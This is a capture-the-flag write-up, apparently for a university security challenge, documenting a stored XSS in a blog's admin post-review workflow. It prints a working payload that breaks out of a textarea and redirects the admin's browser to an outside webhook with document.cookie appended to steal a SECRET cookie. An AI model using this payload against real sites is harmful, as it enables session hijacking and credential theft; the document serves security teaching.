# **Challenge – Go on and censor my posts**

## **Vulnerability**

**Stored Cross-Site Scripting (XSS) in the post review workflow.**
User-controlled content submitted through the suggestions form is improperly handled in the post preview/review page. By breaking out of the `<textarea>` context, arbitrary JavaScript can be injected and later executed in the **admin’s browser** during post review.

## **Where**

The vulnerability is present in the **suggestions/post creation form**, specifically in the **content field**, of the application hosted at:

```
http://ssof2526.challenges.cwte.me:25253
```

The injected payload is executed when the admin reviews the post submitted with **“Update post and send it for admin review”**.

## **Impact**

An attacker can:

* Inject persistent JavaScript through a crafted blog post.
* Execute arbitrary JavaScript in the **admin’s browser**.
* Steal the **admin’s cookies**, including the privileged `SECRET` cookie.

## **Notes**

* The application attempts to escape script injection but fails to correctly sanitize content inside `<textarea>` elements.
* By prematurely closing the `<textarea>` tag, HTML and JavaScript can be injected.
* The post is only sent to the admin when **“Update post and send it for admin review”** is clicked.
* Cookie exfiltration is once again performed using `window.location` and a webhook.

## **Steps to Reproduce**

1. Open the application at:

   ```
   http://ssof2526.challenges.cwte.me:25253
   ```

2. Go to the **suggestions / create post** form.

3. In the **content** field, insert the following payload:

   ```html
   test</textarea>
   <script>
   window.location='https://webhook.site/4751c11a-0772-4c92-804f-66c4048d4c44?cookie=' + document.cookie
   </script>
   <textarea class="form-control" name="content" id="contentArea" rows="10">test
   ```

4. Click **“Create Post”**.

5. You are redirected to a **post preview / confirmation page** that shows the submitted content.

6. Click **“Update post and send it for admin review”**.

7. The post is now queued for admin review.

8. When the **admin opens the post**, the injected `<script>` tag executes in the admin’s browser.

9. The script runs:

   ```js
   document.cookie
   ```

   and redirects the browser to the attacker-controlled webhook.

10. Inspect the webhook logs — a request appears containing the **admin’s cookies**, including the `SECRET` value.

11. Extract the `SECRET` cookie and submit it as the challenge flag.